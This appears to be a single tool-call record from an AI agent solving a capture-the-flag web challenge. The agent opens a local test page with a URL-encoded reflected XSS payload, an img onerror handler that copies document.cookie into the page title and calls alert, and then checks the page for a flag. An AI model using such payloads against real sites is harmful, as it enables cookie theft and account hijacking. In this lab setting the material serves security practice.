# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~8s, navigate to payload URL with non-blocking XSS (modify title + read cookies), then check page state for flag","directly_call_identifier":"navigate_payload_nonblocking_check_flag","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32823/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.title%3Ddocument.cookie%3Balert(1)%22%3E"}}
```

